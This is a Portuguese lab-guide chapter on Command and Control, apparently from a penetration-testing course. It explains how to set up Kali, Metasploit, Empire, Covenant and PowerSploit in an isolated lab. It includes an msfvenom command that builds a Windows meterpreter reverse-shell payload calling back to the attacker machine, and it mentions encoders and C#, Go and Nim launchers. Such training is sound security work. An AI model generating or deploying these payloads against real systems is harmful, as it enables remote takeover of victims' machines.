# Capítulo 7 — Command and Control (C2)

Os labs deste capítulo usam um ambiente com máquina Kali (atacante), um
alvo Windows 10/Server e a máquina `util` com as ferramentas empacotadas.

## Preparação

```bash
export TARGET_IP=10.0.0.70
export KALI_IP=10.0.0.40
cd cloudsetup
./setup.sh        # grava .env
./build.sh        # baixa PowerSploit e Empire, gera wordlist e inventory.txt
cat inventory.txt
```

`build.sh` clona:

- PowerSploit: <https://github.com/PowerShellMafia/PowerSploit>
- PowerShell Empire (BC Security): <https://github.com/BC-SECURITY/Empire>

A wget direta de URLs `raw.githubusercontent.com/...` usada no texto original
foi substituída pelo clone local: o código baixado por commit móvel pode
mudar depois de validado.

## Labs

| Lab | Ferramenta | Onde roda |
| --- | --- | --- |
| 7-1 | Metasploit (`msfvenom` + `exploit/multi/handler`) | Kali |
| 7-2 | Covenant | `util` (Windows/.NET) |
| 7-3 | `msfvenom` com encoders | Kali |
| 7-4 a 7-6 | Launchers em C#, Go e Nim | `util` |

No Kali atual, `msfvenom` e o handler vêm no pacote do Metasploit:

```bash
sudo msfconsole
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=$KALI_IP LPORT=443 -f exe -o /tmp/msf1.exe
```

O Empire 4.x/5.x usa a CLI `ps-empire`:

```bash
sudo ps-empire server      # servidor (terminal 1)
./ps-empire client         # console  (terminal 2, dentro do Empire)
```

## Problemas comuns

| Sintoma | Causa | Solução |
| --- | --- | --- |
| `msfvenom` não encontrado | Metasploit não instalado | `sudo apt install metasploit-framework` |
| Empire não inicia (porta 80/443 ocupada) | nginx/apache ativos | `sudo systemctl stop nginx apache2` |
| Payload não retorna | `LHOST` errado | use o IP da interface acessível pelo alvo |